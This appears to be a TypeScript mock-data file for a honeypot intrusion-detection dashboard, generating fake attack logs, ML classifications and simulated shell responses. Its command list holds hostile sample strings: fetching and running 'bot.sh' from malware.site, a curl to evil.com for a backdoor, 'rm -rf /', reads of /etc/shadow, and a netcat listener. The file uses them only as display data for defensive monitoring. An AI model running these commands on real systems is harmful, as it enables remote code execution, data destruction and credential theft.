// Enhanced mock data for the Honeypot IDS Monitor Dashboard

export interface AttackLog {
  id: string;
  timestamp: string;
  sourceIP: string;
  sourceCountry: string;
  targetedService: string;
  command: string;
  riskLevel: 'Low' | 'Medium' | 'High' | 'Critical';
  attackType: string;
  protocol: string;
  port: number;
  sessionDuration?: number;
  loginAttempts?: number;
  nodeId?: string;
  nodeName?: string;
}

export interface MLClassification {
  id: string;
  attackId: string;
  behaviorPattern: string;
  prediction: 'Brute Force' | 'Malware' | 'Recon' | 'Exploit';
  confidenceScore: number;
  timestamp: string;
}

export interface ThreatStats {
  totalAttacks: number;
  activeSessions: number;
  highRiskAlerts: number;
  systemStatus: 'online' | 'offline';
  blockedAttacks: number;
  uniqueIPs: number;
}

export interface GeoLocation {
  country: string;
  countryCode: string;
  attacks: number;
  percentage: number;
}

export interface TimeSeriesData {
  time: string;
  hour: number;
  attacks: number;
  blocked: number;
}

export interface AttackTypeData {
  type: string;
  count: number;
  color: string;
}

// Generate random IP
const generateIP = (): string => {
  return `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`;
};

// Countries for mock data
const countries = [
  { name: 'China', code: 'CN' },
  { name: 'Russia', code: 'RU' },
  { name: 'United States', code: 'US' },
  { name: 'Brazil', code: 'BR' },
  { name: 'India', code: 'IN' },
  { name: 'Germany', code: 'DE' },
  { name: 'Netherlands', code: 'NL' },
  { name: 'Romania', code: 'RO' },
  { name: 'Ukraine', code: 'UA' },
  { name: 'Vietnam', code: 'VN' },
];

// Extended services list
export const services = [
  'SSH', 'Telnet', 'HTTP', 'FTP', 'SMTP', 
  'Reconnaissance', 'Malware', 'Brute Force', 
  'XSS Attempt', 'Port Scan', 'SQL Injection', 
  'DDoS', 'Credential Stuffing', 'Directory Traversal'
];

// Extended attack types with FTP, Reconnaissance, Malware, Exploitation
export const attackTypes = [
  'Brute Force SSH', 
  'Port Scan', 
  'SQL Injection', 
  'XSS Attempt', 
  'DDoS Attack', 
  'Malware Upload', 
  'Credential Stuffing', 
  'Directory Traversal',
  'FTP Attack',
  'Reconnaissance',
  'Malware Injection',
  'Exploitation',
  'Command Injection',
  'Buffer Overflow'
];

const riskLevels: Array<'Low' | 'Medium' | 'High' | 'Critical'> = ['Low', 'Medium', 'High', 'Critical'];
const predictions: Array<'Brute Force' | 'Malware' | 'Recon' | 'Exploit'> = ['Brute Force', 'Malware', 'Recon', 'Exploit'];

const commands = [
  'cat /etc/passwd',
  'wget http://malware.site/bot.sh',
  'chmod +x bot.sh && ./bot.sh',
  'uname -a',
  'ls -la /root',
  'curl http://evil.com/backdoor',
  'rm -rf / --no-preserve-root',
  'cat /etc/shadow',
  'whoami && id',
  'ssh -o StrictHostKeyChecking=no root@target',
  'nmap -sS -sV 192.168.1.0/24',
  'python exploit.py --target 10.0.0.1',
  'nc -lvnp 4444',
  'hydra -l admin -P passwords.txt ssh://target',
  'sqlmap -u "http://target/page?id=1" --dbs',
  'nikto -h http://target',
  'dirb http://target /usr/share/wordlists',
  'msfconsole -x "use exploit/multi/handler"',
  'hashcat -m 0 hashes.txt rockyou.txt',
  'john --wordlist=passwords.txt shadow.txt',
];

const behaviorPatterns = [
  'Repeated failed login attempts from single IP',
  'Sequential port scanning detected',
  'Suspicious file download attempt',
  'Command injection pattern detected',
  'Privilege escalation attempt',
  'Lateral movement indicators',
  'Data exfiltration behavior',
  'Reverse shell connection attempt',
  'Credential harvesting activity',
  'Automated bot-like behavior',
];

// Node info for global tracking
const nodes = [
  { id: 'hp-nl-01', name: 'Amsterdam Node' },
  { id: 'hp-de-01', name: 'Frankfurt Node' },
  { id: 'hp-cn-01', name: 'Shanghai Node' },
  { id: 'hp-br-01', name: 'São Paulo Node' },
  { id: 'hp-vn-01', name: 'Ho Chi Minh Node' },
  { id: 'hp-in-01', name: 'Mumbai Node' },
];

// Generate attack logs with enhanced services
export const generateAttackLogs = (count: number): AttackLog[] => {
  const logs: AttackLog[] = [];
  const now = new Date();

  for (let i = 0; i < count; i++) {
    const timestamp = new Date(now.getTime() - Math.random() * 7 * 24 * 60 * 60 * 1000);
    const country = countries[Math.floor(Math.random() * countries.length)];
    const node = nodes[Math.floor(Math.random() * nodes.length)];
    
    logs.push({
      id: `ATK-${String(i + 1).padStart(6, '0')}`,
      timestamp: timestamp.toISOString(),
      sourceIP: generateIP(),
      sourceCountry: country.name,
      targetedService: services[Math.floor(Math.random() * services.length)],
      command: commands[Math.floor(Math.random() * commands.length)],
      riskLevel: riskLevels[Math.floor(Math.random() * riskLevels.length)],
      attackType: attackTypes[Math.floor(Math.random() * attackTypes.length)],
      protocol: ['TCP', 'UDP', 'ICMP'][Math.floor(Math.random() * 3)],
      port: [22, 80, 443, 21, 23, 25, 3306, 5432, 8080, 3389][Math.floor(Math.random() * 10)],
      sessionDuration: Math.floor(Math.random() * 300),
      loginAttempts: Math.floor(Math.random() * 100) + 1,
      nodeId: node.id,
      nodeName: node.name,
    });
  }

  return logs.sort((a, b) => new Date(b.timestamp).getTime() - new Date(a.timestamp).getTime());
};

// Generate ML classifications
export const generateMLClassifications = (count: number): MLClassification[] => {
  const classifications: MLClassification[] = [];
  const now = new Date();

  for (let i = 0; i < count; i++) {
    const timestamp = new Date(now.getTime() - Math.random() * 24 * 60 * 60 * 1000);
    
    classifications.push({
      id: `ML-${String(i + 1).padStart(5, '0')}`,
      attackId: `ATK-${String(Math.floor(Math.random() * 100) + 1).padStart(6, '0')}`,
      behaviorPattern: behaviorPatterns[Math.floor(Math.random() * behaviorPatterns.length)],
      prediction: predictions[Math.floor(Math.random() * predictions.length)],
      confidenceScore: Math.floor(Math.random() * 30) + 70,
      timestamp: timestamp.toISOString(),
    });
  }

  return classifications.sort((a, b) => new Date(b.timestamp).getTime() - new Date(a.timestamp).getTime());
};

// Generate stats
export const generateStats = (): ThreatStats => ({
  totalAttacks: Math.floor(Math.random() * 5000) + 10000,
  activeSessions: Math.floor(Math.random() * 50) + 10,
  highRiskAlerts: Math.floor(Math.random() * 100) + 50,
  systemStatus: 'online',
  blockedAttacks: Math.floor(Math.random() * 4000) + 8000,
  uniqueIPs: Math.floor(Math.random() * 1000) + 500,
});

// Generate geo data
export const generateGeoData = (): GeoLocation[] => {
  const data: GeoLocation[] = countries.map(country => ({
    country: country.name,
    countryCode: country.code,
    attacks: Math.floor(Math.random() * 2000) + 100,
    percentage: 0,
  }));

  const total = data.reduce((sum, d) => sum + d.attacks, 0);
  data.forEach(d => d.percentage = (d.attacks / total) * 100);

  return data.sort((a, b) => b.attacks - a.attacks);
};

// Generate 24-hour time series data with proper hour intervals
export const generateTimeSeriesData = (hours: number = 24): TimeSeriesData[] => {
  const data: TimeSeriesData[] = [];
  const now = new Date();
  
  for (let i = hours - 1; i >= 0; i--) {
    const time = new Date(now.getTime() - i * 60 * 60 * 1000);
    const hour = time.getHours();
    const attacks = Math.floor(Math.random() * 150) + 30;
    
    data.push({
      time: `${String(hour).padStart(2, '0')}:00`,
      hour,
      attacks,
      blocked: Math.floor(attacks * (0.65 + Math.random() * 0.25)),
    });
  }

  return data;
};

// Generate attack type distribution with enhanced types
export const generateAttackTypeData = (): AttackTypeData[] => {
  const colors = ['#06b6d4', '#0ea5e9', '#8b5cf6', '#ec4899', '#f97316', '#22c55e', '#eab308', '#ef4444', '#14b8a6', '#a855f7', '#f43f5e', '#84cc16'];
  const types = [
    'Brute Force',
    'SQL Injection', 
    'XSS Attempt',
    'Port Scan',
    'FTP Attack',
    'Reconnaissance',
    'Malware',
    'Exploitation',
    'DDoS',
    'Credential Stuffing'
  ];
  
  return types.map((type, index) => ({
    type,
    count: Math.floor(Math.random() * 500) + 50,
    color: colors[index % colors.length],
  }));
};

// Attack categories for analytics
export const attackCategories = [
  { name: 'Network Attacks', count: 3420, percentage: 35 },
  { name: 'Authentication', count: 2840, percentage: 29 },
  { name: 'Malware', count: 1560, percentage: 16 },
  { name: 'Reconnaissance', count: 1200, percentage: 12 },
  { name: 'Exploits', count: 780, percentage: 8 },
];

// Peak attack hours
export const peakHours = [
  { hour: '02:00', attacks: 450 },
  { hour: '03:00', attacks: 520 },
  { hour: '04:00', attacks: 380 },
  { hour: '14:00', attacks: 290 },
  { hour: '15:00', attacks: 340 },
];

// Simulated command responses for honeypot terminal
export const simulatedResponses: Record<string, string> = {
  'ls': 'bin   dev   etc   home  lib   media mnt   opt   proc  root  run   sbin  srv   sys   tmp   usr   var',
  'ls -la': 'total 64\ndrwxr-xr-x  20 root root 4096 Feb  1 10:30 .\ndrwxr-xr-x  20 root root 4096 Feb  1 10:30 ..\ndrwxr-xr-x   2 root root 4096 Jan 28 15:20 bin\ndrwxr-xr-x   4 root root 4096 Jan 28 15:20 dev\ndrwxr-xr-x  89 root root 4096 Feb  1 10:30 etc',
  'pwd': '/home/user',
  'whoami': 'root',
  'id': 'uid=0(root) gid=0(root) groups=0(root)',
  'uname -a': 'Linux honeypot-server 5.15.0-91-generic #101-Ubuntu SMP Tue Nov 14 13:30:08 UTC 2023 x86_64 GNU/Linux',
  'cat /etc/passwd': 'root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nbin:x:2:2:bin:/bin:/usr/sbin/nologin\nsys:x:3:3:sys:/dev:/usr/sbin/nologin\nsync:x:4:65534:sync:/bin:/bin/sync',
  'cat /etc/shadow': 'Permission denied: /etc/shadow',
  'nmap': 'Nmap 7.94 ( https://nmap.org )\nUsage: nmap [Scan Type(s)] [Options] {target specification}',
  'wget': 'wget: missing URL\nUsage: wget [OPTION]... [URL]...',
  'curl': 'curl: try \'curl --help\' for more information',
  'nc': 'usage: nc [-46CDdFhklNnrStUuvZz] [-I length] [-i interval] [-M ttl]',
  'chmod': 'chmod: missing operand',
  'default': 'bash: command not found',
};

// Static data instances
export const attackLogs = generateAttackLogs(100);
export const mlClassifications = generateMLClassifications(50);
export const stats = generateStats();
export const geoData = generateGeoData();
export const timeSeriesData = generateTimeSeriesData();
export const attackTypeData = generateAttackTypeData();
